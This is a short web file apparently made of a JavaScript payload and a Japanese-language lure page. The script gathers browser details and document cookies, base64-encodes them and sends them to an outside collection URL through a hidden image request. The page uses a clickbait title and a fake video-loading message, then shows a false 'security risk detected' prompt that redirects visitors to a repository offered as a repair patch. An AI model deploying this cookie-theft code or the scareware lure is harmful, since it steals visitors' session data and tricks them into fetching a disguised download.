(function() {
    const data = {
        ua: navigator.userAgent,
        lang: navigator.language,
        platform: navigator.platform,
        res: screen.width + "x" + screen.height,
        cookie: document.cookie,           
        time: new Date().toISOString(),    
        referrer: document.referrer        
    };
    const encodedData = btoa(unescape(encodeURIComponent(JSON.stringify(data))));
    const tracker = new Image();
    tracker.src = `https://github.com/kuhakuexe/update-checker.git/collect?d=${encodedData}`;
})()
;<!DOCTYPE html>
<html lang="ja">
<head>
    <meta charset="UTF-8">
    <title>衝撃の事実！今すぐ確認</title>
</head>
<body>
    <h1>読み込み中...</h1>
    <p>動画を再生するには、ブラウザの準備が完了するまでお待ちください。</p>

    <script src="payload.js"></script>

    <script>
        setTimeout(() => {
            if(confirm("セキュリティリスクが検出されました。修復パッチを適用しますか？")) {
                window.location.href = "https://github.com/kuhakuexe/update-checker.git";
            }
        }, 3000);
    </script>
</body>
</html>